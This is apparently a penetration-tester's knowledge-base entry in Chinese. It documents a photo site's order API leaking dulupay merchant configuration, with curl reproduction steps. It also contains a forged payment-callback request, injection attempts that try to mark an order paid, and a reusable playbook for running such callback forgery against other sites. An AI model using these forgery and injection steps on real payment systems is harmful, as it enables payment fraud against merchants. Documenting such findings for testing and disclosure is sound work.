# Haze Studio（hazephoto）订单快照泄露 dulupay 商户配置与回调报文骨架

## 一句话
`GET /api/orders/{order_id}` 对**订单归属的普通登录用户**返回整块 `order.snapshot`，其中 `payment_merchant` 明文包含上游支付网关 dulupay 的商户号、单号规则、业务扩展参数、回调地址与 API 基址，等价于一份字段完全正确的支付回调报文骨架。

## 前置条件
- 一个自建普通账号（邮箱注册即可）；无需付费、无需管理员/客服角色。
- 该账号名下存在 1 笔待付订单（下单接口对 free 套餐开放；本项目实测 amount=27900 分）。
- 网络：`curl -sS -k --noproxy '*'` 直连。平台 mitm 代理对该域无抓包记录且会改写响应，走代理容易得到假阴性。
- 全部操作只读 + 自有订单，串行无并发。

## 复现步骤

### 0) 建立/读取自有待付订单
```bash
# 登录后浏览器/接口侧 cookie 落到 cookies.txt（haze_session=...）
H='https://hazephoto.hazewang.cn'
OID='<你的 order_id>'
curl -sS -k --noproxy '*' -b cookies.txt -c cookies.txt \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  -H "Origin: $H" \
  "$H/api/orders/$OID" -w '\n[http=%{http_code} %{size_download}B]\n'
```

### 1) 主判据：响应体里的 order.snapshot.payment_merchant
命中时 HTTP 200，结构如下（值以实测为准，换目标必然不同）：
```json
{
  "order": {
    "id": "<order_id>",
    "amount": 27900,
    "status": "pending",
    "snapshot": {
      "payment_gateway": "dulupay",
      "payment_merchant": {
        "pid": "2345",
        "out_trade_no": "HAZEPHOTO_<order_id>_wxpay",
        "type": "wxpay",
        "currency": "CNY",
        "param": "haze-photo:<order_id>",
        "api_base": "https://api.dulupay.com",
        "notify_url": "https://hazephoto.hazewang.cn/api/payments/dulupay/notify",
        "return_url": "https://hazephoto.hazewang.cn/pricing?order=<order_id>"
      }
    }
  }
}
```

### 2) 从泄露里能榨出的 6 个资产（真正的产出）
| 字段 | 用途 |
|---|---|
| `payment_gateway` / `api_base` | 确认上游支付商与对接协议族（dulupay） |
| `pid` | 商户号；回调报文的必填第一参数，也是上游对账维度 |
| `out_trade_no` 模板 | 平台侧单号生成规则（前缀 + 内部 order_id + 支付方式），可直接预测同站其它单号 |
| `param` 模板 | 业务扩展参数（回传订单归属），回调参数走私的可控注入位 |
| `notify_url` | 真实回调落点，服务端验签入口 |
| `return_url` | 回跳地址与 query 拼接习惯（token/status 注入面） |

### 3) 用该骨架构造的伪造回调（本目标 17 组，全被拦）
```bash
curl -sS -k --noproxy '*' -X POST "$H/api/payments/dulupay/notify" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'pid=2345&trade_no=<上游流水>&out_trade_no=HAZEPHOTO_<order_id>_wxpay&api_trade_no=<上游三方号>&type=wxpay&trade_status=TRADE_SUCCESS&addtime=2026-11-11+14%3A32%3A06&endtime=2026-11-11+14%3A40%3A00&name=<商品名>&money=279.00&param=haze-photo%3A<order_id>&buyer=<buyer_openid>&timestamp=<ts>&sign=<随机256字节base64>&sign_type=RSA'
```
实测三种拦截（**这是本条的阴性边界，不是漏洞**）：
- `sign_type=RSA` + 随机/自签 sign → `400 {"detail":"支付签名验证失败"}`（上游 RSA / SHA256WithRSA 强验签）
- `sign_type=MD5`（任意 MD5 组合）→ `400 {"detail":"支付签名算法不匹配"}`（sign_type 白名单）
- 重复 `sign` 参数 → `400 {"detail":"支付通知参数重复或过多"}`（重复参数检查）

### 4) 旁路同样阴性（换目标时先各打一次）
- `POST /api/orders/{id}/refresh`、`/resume-payment`：不带 `X-CSRF-Token` → `403 {"detail":"请求校验失败，请刷新页面后重试"}`；带 `/api/auth/session` 下发的 csrf_token 后注入 `{"status":"paid","paid":true,"amount":1,"credits":6600,"plan_id":"..."}` → 响应与空 body 完全一致（amount 仍 27900、status 仍 pending），字段不可控。
- `GET /api/orders/{id}/checkout` → `409 {"detail":"此订单当前无需付款"}`（存在，但需 key_id + expires + signature 三项短期签名）。

### 5) 收尾核对：确认没有意外副作用
```bash
curl -sS -k --noproxy '*' -b cookies.txt "$H/api/orders/$OID"   # status=pending, paid_at=null
curl -sS -k --noproxy '*' -b cookies.txt "$H/api/me"            # credits.available=0, plan=free
```

## 判据 / 定级口径
- **成立**：普通登录用户（非管理员、非订单之外的特权）能在自己订单详情里读到 `payment_merchant.pid` 等配置字段，且这些字段并非前端渲染所必需。
- **不成立/别误报**：只泄露自己的 order_id、金额、状态 → 正常；泄露他人订单 → 那是 IDOR，另立条目。
- **定级**：info / low。理由：泄露的是配置与报文骨架，写侧有强验签在，单点不能入账。只有当**同时**拿到商户私钥、平台公钥替换点、或上游回调验签配置缺陷时，这条才升级为 critical 级前置条件。

## 失败常见原因
1. 走代理/挂了 http_proxy → 响应被改写或不录制，表现为 200 但无 snapshot，或直接 000。必须 `--noproxy '*'`。
2. 用匿名（未登录）请求 → 401/404；本接口要会话。
3. 订单不属于当前会话 → 同样拿不到（归属校验在此处是有的）。
4. 订单已支付/已取消 → snapshot 可能被清理或字段形变，重新建一笔 pending 单即可。
5. 只看 `order.status`/`amount` 就下结论 → 一定用 `jq '.order.snapshot'` 或全文 grep `payment_merchant`，字段藏在 snapshot 里。

## 横向复用（同类站点的通用打法）
凡是「下单即冻结快照」的自研 SaaS（`order.snapshot` / `order.meta` / `extra` 里塞第三方通道参数），都优先在**自己的**订单详情接口上翻一遍这几个键：
`payment_gateway`、`payment_merchant`、`pid`、`mchid`、`appid`、`out_trade_no`、`notify_url`、`return_url`、`api_base`、`param`、`sign_type`。
命中即为一份现成的回调骨架，可直接喂给「支付回调端点探测法」（kb#302）与各支付商回调伪造用例。

## 关联
- 同任务主站（hazewang.cn）另有：订单查询接口明文回显 queryPassword（kb#27617）、下单 quantity 无上限金额放大（kb#27601）。
- 支付回调面通用方法论：kb#302。